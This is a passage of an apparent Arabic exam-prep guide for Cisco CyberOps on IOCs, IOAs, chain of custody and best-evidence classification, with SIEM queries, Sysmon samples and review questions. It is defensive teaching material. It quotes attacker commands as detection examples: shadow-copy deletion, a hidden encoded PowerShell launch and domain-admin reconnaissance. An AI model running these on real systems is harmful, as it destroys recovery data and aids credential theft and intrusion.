بعد تحليل عينة، استخرج المحلل هذه المؤشرات وبحث عنها في الـ SIEM (استعلام تمثيلي بلغة بحث عامة):

```text
index=proxy OR index=dns OR index=edr
  (dest_domain="cdn-update.example.net" OR dest_ip="198.51.100.23"
   OR file_sha256="3f5a8c1d9b0e7f2a4c6b8d0e1f3a5c7b9d1e3f5a7c9b1d3e5f7a9c1b3d5e7f9a")
| stats count min(_time) as first_seen max(_time) as last_seen by host, src_ip
```

```text
host           src_ip        count  first_seen            last_seen
FIN-PC-015     10.10.20.15   412    2026-03-12 07:58:03   2026-03-14 10:15:22
HR-PC-007      10.10.21.33   3      2026-03-14 09:44:10   2026-03-14 09:44:51
```

ظهر جهاز ثانٍ لم يُنبَّه عليه. البحث بالمؤشر (IOC sweep) كشف **نطاق الحادثة** الحقيقي. والـ Hash هنا قيمة توضيحية وليس لعينة حقيقية.

#### الأخطاء الشائعة

- **الاعتماد على Hashes فقط**، وهي أسهل ما يغيره المهاجم.
- **حظر عنوان IP لخدمة سحابية مشتركة** فتنقطع خدمات مشروعة كثيرة.
- **عدم إعطاء المؤشر تاريخ صلاحية** فتمتلئ قوائم الحظر بمؤشرات قديمة تسبب إيجابيات كاذبة.
- **الخلط بين IOC وIOA:** الأول دليل على ما حدث، والثاني على ما يجري الآن (انظر 3.3.d).
- **عدم البحث بأثر رجعي** في السجلات القديمة بعد الحصول على مؤشر جديد.

#### استكشاف الأعطال

1. **مؤشر يطابق آلاف الأحداث:** غالباً مؤشر عام (مثل عنوان CDN أو Hash لملف نظام)؛ تحقق من مصدره وسياقه.
2. **لا نتائج رغم إصابة مؤكدة:** تحقق من أن السجلات المطلوبة تُجمع وأن مدة الاحتفاظ تغطي الفترة، وجرب صيغ الحقول المختلفة (أحرف كبيرة/صغيرة في الـ Hash).
3. **المؤشر يطابق جهاز ماسح ثغرات داخلي:** أضف سياق الأصول ليُستثنى الماسح بعد التأكد.
4. **تضارب في درجة ثقة مصادر الاستخبارات:** فضّل المصدر الذي يقدم سياقاً وأدلة، وسجل الاختلاف.

#### نقاط مهمة للامتحان

- الـ IOC دليل على أن الاختراق **حدث** (تفاعلي/رجعي).
- أنواعها: ذرية (IP، نطاق)، ومحسوبة (Hash)، وسلوكية.
- هرم الألم: Hash أسهلها تغييراً، والـ TTPs أصعبها.
- STIX صيغة الوصف، وTAXII بروتوكول النقل.
- استخدام IOC للبحث في كل البيئة يكشف نطاق الحادثة.

#### أسئلة مراجعة

1. أي المؤشرات التالية أسهل على المهاجم تغييراً: الـ Hash، أم النطاق، أم الـ TTP؟
   <details><summary>الإجابة</summary>الـ Hash، لأن تغيير بايت واحد في الملف يغيره كلياً.</details>
2. ما الفرق بين STIX وTAXII؟
   <details><summary>الإجابة</summary>STIX لغة/صيغة لوصف معلومات التهديد، وTAXII بروتوكول لنقلها وتبادلها بين الأنظمة.</details>
3. لماذا يجب أن يكون للمؤشر الذري مدة صلاحية؟
   <details><summary>الإجابة</summary>لأن العناوين والنطاقات تتغير ملكيتها واستخدامها بسرعة، فالمؤشر القديم قد يطابق خدمة بريئة ويسبب إيجابيات كاذبة.</details>
4. أعط مثالاً لمؤشر اختراق سلوكي.
   <details><summary>الإجابة</summary>إنشاء حساب ضمن مجموعة المسؤولين ثم مسح سجل الأمان بعد دقائق، أو اتصالات منتظمة كل 60 ثانية إلى نطاق جديد.</details>
5. ما الفائدة من «البحث بالمؤشر» (IOC sweep) بعد حادثة؟
   <details><summary>الإجابة</summary>تحديد كل الأجهزة والحسابات المتأثرة، أي نطاق الحادثة الحقيقي، لا الجهاز الذي نُبِّه عليه فقط.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [4.2 استخبارات التهديدات في كتاب CCST](../ccst-cybersecurity-100-160/04-vulnerability-and-risk-management.md#topic-4.2).
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.3.c.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.3.d"></a>
### 3.3.d — مؤشرات الهجوم (Indicators of attack)

#### الشرح

**مؤشر الهجوم (IOA — Indicator of Attack)** يركز على **نية المهاجم وسلوكه أثناء التنفيذ** لا على الأثر الذي تركه. هو استباقي (Proactive): يحاول اكتشاف الهجوم **وهو يجري** قبل اكتمال هدفه، بغض النظر عن الأداة أو الملف المستخدم. إذا كان الـ IOC يقول «هذا الملف ذو الـ Hash X ضار»، فإن الـ IOA يقول «عملية تقرأ ذاكرة `lsass.exe` ثم تتصل بجهاز آخر عبر SMB لتشغيل خدمة عن بعد — هذا سلوك سرقة بيانات اعتماد ثم حركة جانبية، أياً كانت الأداة».

**أمثلة على مؤشرات الهجوم:**

- تطبيق Office يشغل `powershell.exe` بأمر مُرمّز (`-EncodedCommand`).
- عملية غير متوقعة تفتح ذاكرة `lsass.exe`.
- حذف النسخ الظلية (`vssadmin delete shadows`) قبل تشفير جماعي.
- إنشاء خدمة عن بعد (حدث 7045) على عدة أجهزة من حساب واحد خلال دقائق.
- اتصالات منتظمة (Beaconing) إلى نطاق جديد التسجيل.
- تنفيذ أوامر استطلاع متتابعة: `whoami` ثم `net group "domain admins" /domain` ثم `nltest /dclist:`.

**العلاقة بـ MITRE ATT&CK:** مؤشرات الهجوم تُكتب عادة كتقنيات ATT&CK: مثلاً T1059.001 (PowerShell)، وT1003.001 (تفريغ ذاكرة LSASS)، وT1490 (تعطيل الاسترداد)، وT1021.002 (SMB/Windows Admin Shares). وهذا يربطها بالـ TTPs في قمة هرم الألم.

| الجانب | IOC | IOA |
|---|---|---|
| السؤال | ماذا حدث؟ | ماذا يحدث الآن وماذا يريد المهاجم؟ |
| التوقيت | بعد الاختراق (رجعي) | أثناء الهجوم (استباقي) |
| الطبيعة | أثر ثابت: Hash، IP، نطاق | سلوك وتسلسل أحداث |
| التهرب منه | سهل بتغيير الأداة | صعب: يتطلب تغيير الأسلوب |
| الإيجابيات الكاذبة | قليلة إن كان المؤشر دقيقاً | أكثر، يحتاج سياقاً |
| الاستخدام | البحث والحظر وتحديد النطاق | الكشف المبكر وإيقاف السلسلة |

**لماذا تحتاج الاثنين؟** الـ IOC سريع ورخيص ودقيق لما هو معروف، والـ IOA يكشف الهجمات الجديدة وهجمات «العيش على موارد النظام» التي لا تستخدم ملفات ضارة أصلاً. منصات EDR الحديثة تستخدم الـ IOA أساساً لقرارات المنع.

```mermaid
sequenceDiagram
    participant U as المستخدم
    participant W as WINWORD.EXE
    participant P as powershell.exe
    participant L as lsass.exe
    U->>W: يفتح مرفقاً
    W->>P: يشغل -EncodedCommand (IOA 1)
    P->>P: ينزل أداة في الذاكرة
    P->>L: يقرأ الذاكرة (IOA 2)
    P->>P: اتصال SMB لجهاز آخر (IOA 3)
    Note over W,L: تسلسل السلوك يكشف الهجوم أياً كانت الأداة
```

#### مثال عملي

حدث إنشاء عملية من Sysmon (المعرف 1) — مخرجات تمثيلية مختصرة:

```text
Event ID: 1  Process Create
UtcTime: 2026-03-14 09:41:07.112
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine: powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBi...
User: CORP\fatima
ParentImage: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
ParentCommandLine: "WINWORD.EXE" /n "C:\Users\fatima\Downloads\Invoice_0314.docm"
Hashes: SHA256=...
```

ثم بعد دقيقتين حدث Sysmon بالمعرف 10 (وصول إلى عملية):

```text
Event ID: 10  ProcessAccess
SourceImage: C:\Users\fatima\AppData\Local\Temp\rt.exe
TargetImage: C:\Windows\System32\lsass.exe
GrantedAccess: 0x1010
```

لا يحتاج المحلل أن يعرف `rt.exe` أو الـ Hash الخاص به؛ التسلسل (Word ← PowerShell مخفي ومرمز ← أداة تفتح lsass) مؤشر هجوم واضح لسرقة بيانات الاعتماد، والقرار: عزل الجهاز فوراً وإعادة تعيين كلمة مرور الحساب.

#### الأخطاء الشائعة

- **انتظار مطابقة Hash** قبل التحرك بينما السلوك يصرخ بالهجوم.
- **قواعد IOA دون سياق** تطلق على أدوات الإدارة المشروعة (مثلاً فريق الـ IT يستخدم PowerShell عن بعد).
- **الخلط في الامتحان:** «يركز على النية والسلوك» = IOA؛ «أثر بعد الحدث» = IOC.
- **عدم جمع أحداث العمليات وسطور الأوامر** (مثل Sysmon أو تدقيق 4688 مع نص الأمر الكامل)، فلا يمكن رؤية الـ IOA أصلاً.
- **إهمال تسلسل الوقت:** حدث منفرد عادي، والتسلسل هو المؤشر.

#### استكشاف الأعطال

1. **قاعدة IOA تطلق كثيراً على أدوات الـ IT:** استثنِ بحساب الخدمة والجهاز المصدر وتوقيع البرنامج، لا باسم الأداة فقط.
2. **لا ترى نص الأمر الكامل في الحدث 4688:** فعّل Policy «تضمين نص الأمر (Command line) في أحداث إنشاء العمليات» أو استخدم Sysmon.
3. **الهجوم مر دون IOA:** راجع تغطيتك مقابل مصفوفة ATT&CK لتعرف التقنيات غير المرصودة.
4. **وصول إلى lsass من برنامج حماية:** بعض الأدوات الأمنية الشرعية تفعل ذلك؛ استثنها بالمسار والتوقيع.

#### نقاط مهمة للامتحان

- الـ IOA استباقي يركز على السلوك والنية؛ الـ IOC رجعي يركز على الأثر.
- الـ IOA أصعب على المهاجم تفاديه لأنه مرتبط بالـ TTPs.
- يكشف الهجمات بلا ملفات وهجمات الأدوات الشرعية.
- يُعبر عنه غالباً بتقنيات MITRE ATT&CK.
- يحتاج بيانات غنية: إنشاء العمليات وسطور الأوامر والوصول إلى العمليات والشبكة.

#### أسئلة مراجعة

1. أي النوعين يساعد على إيقاف هجوم برنامج فدية جديد قبل اكتمال التشفير؟
   <details><summary>الإجابة</summary>مؤشر الهجوم (IOA)، مثل كشف حذف النسخ الظلية والتشفير الجماعي، لأنه لا يحتاج معرفة مسبقة بالعينة.</details>
2. «عنوان IP لـ Server C2 معروف» — IOC أم IOA؟
   <details><summary>الإجابة</summary>IOC (مؤشر ذري يدل على اختراق).</details>
3. مهاجم غيّر أداته وأعاد بناءها فتغير الـ Hash. لماذا يبقى كشف الـ IOA فعالاً ضده؟
   <details><summary>الإجابة</summary>لأن الـ IOA يراقب السلوك (مثل قراءة ذاكرة lsass ثم تنفيذ عن بعد عبر SMB) لا بصمة الملف، فالأداة الجديدة تُكشف ما دام الأسلوب نفسه، وتغيير الأسلوب كله مكلف للمهاجم.</details>
4. ما الحدث في Sysmon الذي يكشف قراءة ذاكرة عملية أخرى؟
   <details><summary>الإجابة</summary>المعرف 10 (ProcessAccess).</details>
5. اذكر مؤشرَي هجوم يسبقان عادة تشفير الفدية.
   <details><summary>الإجابة</summary>حذف النسخ الظلية (`vssadmin delete shadows`)، وتعطيل خيارات الاسترداد أو خدمات الـ Backup، وإيقاف برامج الحماية، وسرقة البيانات إلى السحابة.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [5.2 MITRE ATT&CK والـ TTPs في كتاب CCST](../ccst-cybersecurity-100-160/05-incident-handling.md#topic-5.2).
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.3.d.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.3.e"></a>
### 3.3.e — تسلسل العهدة (Chain of custody)

#### الشرح

**تسلسل العهدة (Chain of custody)** هو التوثيق الزمني المتصل لكل من **جمع** الدليل و**نقله** و**حفظه** و**فحصه**، بحيث يمكن إثبات أن الدليل المقدم في النهاية هو نفسه الذي جُمع في البداية ولم يُعبث به. بدونه قد يُرفض الدليل أمام المحكمة، أو يُشكك فيه في إجراء تأديبي داخلي، حتى لو كان صحيحاً تقنياً. ولذلك هو جزء من دور الإسناد: الإسناد الذي لا يقوم على دليل موثوق النقل لا قيمة قانونية له.

**عناصر سجل العهدة (Chain of custody form):**

| الحقل | مثال |
|---|---|
| معرف الدليل الفريد | EV-2026-031-001 |
| الوصف | قرص SSD سعة 512GB، رقم تسلسلي S3Z9NX0..، من FIN-PC-015 |
| مكان وزمن الجمع (بالمنطقة الزمنية) | مكتب المالية، 2026-03-14 11:02 UTC+3 |
| من جمعه | اسم المحقق وتوقيعه |
| طريقة الجمع والأداة | نسخة بت-ببت عبر جهاز منع الكتابة (Write blocker) |
| قيم الـ Hash | SHA-256 للأصل وللنسخة، ويجب أن تتطابق |
| كل عملية تسليم | من سلّم، لمن، متى، لماذا، توقيع الطرفين |
| مكان الحفظ | خزانة أدلة مقفلة، غرفة رقم، سجل دخول |

**المبادئ الأساسية:**

1. **التقليل من لمس الأصل:** يُعمل على **نسخة جنائية (Forensic image)**، ويُحفظ الأصل مختوماً.
2. **التحقق بالـ Hash:** يُحسب الـ Hash للأصل عند الجمع، ثم للنسخة، ثم عند كل فحص؛ أي اختلاف يعني تغيراً.
3. **التعبئة والختم:** أكياس مضادة للكهرباء الساكنة لوسائط التخزين، وأختام تكشف العبث (Tamper-evident) مع توقيع على الختم.
4. **التوثيق المتزامن:** تصوير الجهاز وشاشته وكابلاته قبل الفصل، وتسجيل كل خطوة في لحظتها.
5. **الوصول المحدود:** عدد قليل من الأشخاص المخولين، وكل وصول مسجل.

وتسلسل العهدة يشمل الأدلة الرقمية الصرفة أيضاً: ملف سجل مصدّر من الـ SIEM، أو PCAP، أو صورة ذاكرة، يجب أن يُحسب لكل منها Hash ويُسجل من صدّره ومتى ومن أي نظام. ويرتبط هذا بالمعيار NIST SP 800-86 (انظر 5.6) وبمرحلة الاحتواء في SP 800-61 التي توصي بتوثيق جمع الأدلة.

```mermaid
flowchart LR
    C["جمع: المحقق أ\n+ Hash + صور"] --> T["نقل مختوم\nتوقيع أ وب"]
    T --> S["حفظ: خزانة الأدلة\nسجل دخول"]
    S --> E["فحص على نسخة: المحلل ج\nتحقق Hash"]
    E --> R["تقرير / محكمة\nسجل عهدة متصل"]
```

#### مثال عملي

تصدير PCAP من مستشعر وتوثيقه رقمياً على Linux:

```bash
$ sha256sum case031_sensor2_0900-1000.pcap | tee case031_sensor2.sha256
7d1e0a5f3c9b2e4d6f8a0c1e3b5d7f9a1c3e5b7d9f1a3c5e7b9d1f3a5c7e9b1d  case031_sensor2_0900-1000.pcap
$ cp case031_sensor2_0900-1000.pcap /evidence/case031/ && sha256sum -c case031_sensor2.sha256
case031_sensor2_0900-1000.pcap: OK
```

ثم يُضاف سطر في سجل العهدة (قيمة الـ Hash توضيحية):

| الوقت (UTC) | الإجراء | من | إلى | Hash مطابق؟ | ملاحظة |
|---|---|---|---|---|---|
| 2026-03-14 08:10 | تصدير من المستشعر 2 | محلل الطبقة 2 | مخزن الأدلة | نعم | أمر tcpdump وفلتر الوقت موثقان |
| 2026-03-15 06:30 | نسخة للتحليل | أمين الأدلة | فريق التحليل | نعم | الأصل لم يُفتح |

#### الأخطاء الشائعة

- **فحص القرص الأصلي مباشرة** وتشغيل نظامه، فتتغير أوقات الوصول وتضيع قيمة الدليل.
- **فجوة زمنية في السجل:** ساعتان لا يُعرف فيهما من كان يحمل الدليل تكفيان للطعن فيه.
- **عدم ذكر المنطقة الزمنية** فتتعارض الأوقات بين الأنظمة.
- **حساب الـ Hash بعد النسخ فقط** وليس عند الجمع.
- **إرسال الأدلة بالبريد العادي أو حفظها في مجلد مشترك** دون تحكم في الوصول.

#### استكشاف الأعطال

1. **الـ Hash لا يتطابق بين الأصل والنسخة:** أعد النسخ بجهاز منع الكتابة، وتحقق من القطاعات التالفة (أدوات النسخ تسجلها)، ووثق السبب.
2. **دليل جُمع قبل استدعاء فريق الاستجابة دون توثيق:** وثّق فوراً ما تعرفه بشهادة من جمعه، واذكر الفجوة بصدق في التقرير.
3. **الجهاز يعمل وفيه أدلة متطايرة:** اجمع الذاكرة أولاً وفق ترتيب التطاير (5.6.a) قبل إطفائه.
4. **طلب جهة قانونية نسخة:** سلّم نسخة موثقة بالـ Hash وسجل التسليم، واحتفظ بالأصل.

#### نقاط مهمة للامتحان

- تسلسل العهدة يوثق من لمس الدليل ومتى ولماذا وكيف حُفظ، بلا فجوات.
- التحقق من السلامة بالـ Hash (مثل SHA-256) عند كل مرحلة.
- العمل على نسخة جنائية لا على الأصل، مع جهاز منع الكتابة.
- الدليل بلا تسلسل عهدة قد يُرفض قانونياً.
- ينطبق على الأدلة الرقمية الصرفة (سجلات، PCAP، صور ذاكرة) أيضاً.

#### أسئلة مراجعة

1. ما الهدف الرئيسي من تسلسل العهدة؟
   <details><summary>الإجابة</summary>إثبات أن الدليل لم يُغير أو يُعبث به منذ جمعه حتى تقديمه، عبر توثيق متصل لكل من تعامل معه.</details>
2. كيف تثبت أن النسخة الجنائية مطابقة للقرص الأصلي؟
   <details><summary>الإجابة</summary>بحساب Hash (مثل SHA-256) للأصل وللنسخة ومقارنتهما؛ التطابق يثبت التماثل.</details>
3. لماذا يُستخدم جهاز منع الكتابة؟
   <details><summary>الإجابة</summary>ليمنع أي كتابة على القرص الأصلي أثناء النسخ أو الفحص، فيحافظ على سلامته.</details>
4. اذكر ثلاثة حقول أساسية في نموذج تسلسل العهدة.
   <details><summary>الإجابة</summary>معرف الدليل ووصفه، ومن جمعه ومتى وأين، وكل عملية تسليم (من، لمن، متى، لماذا) مع قيم الـ Hash والتوقيعات.</details>
5. محلل صدّر سجلات من الـ SIEM وأرسلها كمرفق بريد لزميل. ما المشكلة من منظور العهدة؟
   <details><summary>الإجابة</summary>لم يُحسب Hash ولم يُسجل التسليم، والبريد ليس وسيلة حفظ محكومة الوصول؛ فيمكن الطعن في سلامة الملف ومصدره.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [5.2 التعامل مع الأدلة وتسلسل العهدة في كتاب CCST](../ccst-cybersecurity-100-160/05-incident-handling.md#topic-5.2).
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.3.e.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.4.a"></a>
### 3.4.a — الدليل الأفضل (Best evidence)

#### الشرح

هذا الموضوع والموضوعان التاليان تحت الهدف 3.4 «حدد نوع الدليل المستخدم بناءً على السجلات المقدمة». في الامتحان ستُعطى وصفاً لدليل أو مقطعاً من سجل، ويُطلب منك تصنيفه: **أفضل** أم **معزز** أم **غير مباشر**. وهذه المصطلحات مستعارة من قواعد الإثبات القانونية، لكن Cisco تستخدمها بمعنى عملي في التحقيق الرقمي.

**الدليل الأفضل (Best evidence)** هو الدليل **في حالته الأصلية** أو أقرب ما يكون إليها: القرص الصلب الأصلي، أو ملف السجل الأصلي على النظام الذي أنتجه، أو الجهاز نفسه. أصل الفكرة «قاعدة الدليل الأفضل» (Best evidence rule) في القانون: لإثبات محتوى وثيقة يُقدم الأصل لا وصف شخص لها ولا نسخة غير موثقة. وفي العالم الرقمي يُقبل عادة **النسخة الجنائية المطابقة بت-ببت** والمثبتة بالـ Hash كبديل مكافئ للأصل، لأن الأصل نفسه يجب حفظه وعدم تشغيله.

**أمثلة على الدليل الأفضل:**

- القرص الأصلي لجهاز المشتبه، أو صورته الجنائية المثبتة بالـ Hash.
- ملف `.evtx` الأصلي المأخوذ من الـ Domain Controller مع Hash.
- ملف PCAP الأصلي من المستشعر كما كُتب.
- الجهاز المحمول المضبوط نفسه.
- الوثيقة الأصلية الموقعة (في سياق غير رقمي).

**ما ليس دليلاً أفضل:** صورة شاشة (Screenshot) لسجل، أو ملخص كتبه محلل، أو تقرير مستخرج من الـ SIEM بعد التطبيع (Normalization) فقد بعض الحقول، أو شهادة موظف بما رآه على الشاشة. هذه قد تكون أدلة مفيدة، لكنها ليست الأصل.

**لماذا يهم التمييز؟** لأن قوة القضية تعتمد على وجود الأصل أو نسخته الموثقة. إن لم يتوفر الأصل (مثلاً سجلات طُويت ومُسحت)، يُبنى الاستنتاج على أدلة معززة وغير مباشرة، وتنخفض درجة الثقة.

| النوع | التعريف المختصر | مثال من SOC |
|---|---|---|
| الأفضل (Best) | الأصل أو نسخة مطابقة موثقة | القرص الأصلي / صورته بالـ Hash |
| المعزز (Corroborative) | يدعم دليلاً آخر ويؤكده | سجل الـ Firewall يؤكد اتصالاً رآه الـ EDR |
| غير المباشر (Indirect/Circumstantial) | يتطلب استنتاجاً للوصول إلى الحقيقة | الجهاز كان متصلاً في وقت الهجوم واسم المستخدم مسجل |

```mermaid
flowchart TD
    Q{"هل هذا هو الأصل أو نسخة مطابقة مثبتة بالـ Hash؟"} -- نعم --> B["دليل أفضل"]
    Q -- لا --> Q2{"هل يؤكد دليلاً آخر من مصدر مستقل؟"}
    Q2 -- نعم --> C["دليل معزز"]
    Q2 -- لا --> Q3{"هل يحتاج استنتاجاً ليثبت الواقعة؟"}
    Q3 -- نعم --> I["دليل غير مباشر"]
```

#### مثال عملي

سيناريو: موظف متهم بتسريب ملف تصاميم. لدى المحقق:

1. **قرص الحاسوب المحمول للموظف** نُسخ بجهاز منع الكتابة، وطابق SHA-256 النسخة مع الأصل، وفي النسخة ملف أرشيف يحوي التصاميم بتاريخ إنشاء يوم الواقعة ← **دليل أفضل**.
2. **سجل الـ Proxy** يُظهر رفع 2.3 GB إلى خدمة تخزين سحابي شخصية من عنوان الجهاز في الوقت نفسه ← **معزز** (يؤكد ما في القرص).
3. **سجل بطاقة دخول المبنى** يُظهر الموظف في المكتب وقتها ← **غير مباشر** (لا يثبت الرفع، لكن يسمح باستنتاج وجوده).

توثيق الدليل الأفضل:

```text
Evidence ID : EV-2026-044-001
Source      : Laptop LT-ENG-022, SSD serial S4EVNX0R (representative)
Acquisition : hardware write blocker, raw image (dd), 2026-03-20 07:41 UTC
SHA-256 src : 4b1f...e90c
SHA-256 img : 4b1f...e90c   -> MATCH
```

#### الأخطاء الشائعة

- **اعتبار صورة الشاشة دليلاً أفضل:** هي تمثيل للأصل لا الأصل.
- **اعتبار تقرير الـ SIEM المُطبَّع أصلاً:** التطبيع قد يغير الحقول والأوقات؛ الأصل هو السجل الخام من المصدر.
- **تشغيل الجهاز الأصلي للفحص** فيفقد صفته كأصل سليم.
- **عدم حساب الـ Hash** فلا يمكن إثبات أن النسخة تعادل الأصل.
- **الخلط بين «الأفضل» و«الأقوى»:** التصنيف يتعلق بكونه الأصل، لا بقوة دلالته.

#### استكشاف الأعطال

1. **الأصل لم يعد متاحاً (سجل دُوّر):** استخدم أقرب نسخة موثقة (مثل الأرشيف في الـ SIEM مع Hash التخزين)، ووثق أنها ليست الأصل.
2. **القرص مشفر بالكامل:** يجب الحصول على مفتاح الاسترداد بالطريق الرسمي، أو جمع الذاكرة والبيانات أثناء تشغيل الجهاز قبل إطفائه.
3. **الأصل في السحابة:** اطلب تصديراً رسمياً من مزود الخدمة مع بيانات وصفية وHash، ووثق طريقة الطلب.
4. **Hash النسخة لا يطابق:** لا تعتبرها دليلاً أفضل حتى يُعاد النسخ ويتطابق.

#### نقاط مهمة للامتحان

- الدليل الأفضل = الأصل أو نسخة مطابقة تماماً ومثبتة بالـ Hash.
- صور الشاشة والملخصات والشهادات ليست دليلاً أفضل.
- الصورة الجنائية بت-ببت مع Hash مطابق تُعامل كدليل أفضل.
- غياب الدليل الأفضل يضعف القضية ويجعلها تعتمد على المعزز وغير المباشر.
- في سؤال الامتحان ابحث عن كلمات «الأصل» (Original) و«غير المعدل» (Unaltered).

#### أسئلة مراجعة

1. صورة جنائية لقرص مع SHA-256 مطابق للأصل. ما نوع هذا الدليل؟
   <details><summary>الإجابة</summary>دليل أفضل (Best evidence).</details>
2. محلل قدم صورة شاشة (Screenshot) لتنبيه SIEM. هل هي دليل أفضل؟
   <details><summary>الإجابة</summary>لا؛ هي تمثيل للبيانات، والأصل هو السجل الخام في النظام المصدر.</details>
3. لماذا يُعمل على نسخة لا على الأصل؟
   <details><summary>الإجابة</summary>للحفاظ على الأصل سليماً دون تغيير، فيبقى صالحاً كدليل أفضل ويمكن إعادة التحقق منه.</details>
4. ما الأصل في قضية تعتمد على تنبيه من IDS؟
   <details><summary>الإجابة</summary>ملف الـ PCAP الأصلي الذي التقطه المستشعر (والسجل الخام للتنبيه)، لا الوصف أو التقرير اللاحق.</details>
5. ما الذي يحدد أن الدليل «أفضل» وليس «معززاً»؟
   <details><summary>الإجابة</summary>كونه المصدر الأصلي غير المعدل للواقعة، بينما المعزز دليل إضافي من مصدر آخر يدعم دليلاً موجوداً.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Interpreting OS, SIEM, SOAR, application and command-line logs, and classifying best, corroborative and indirect evidence](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-03-log-interpretation-evidence-types/README.md) — المستوى الأساسي.
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.4.a.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.4.b"></a>
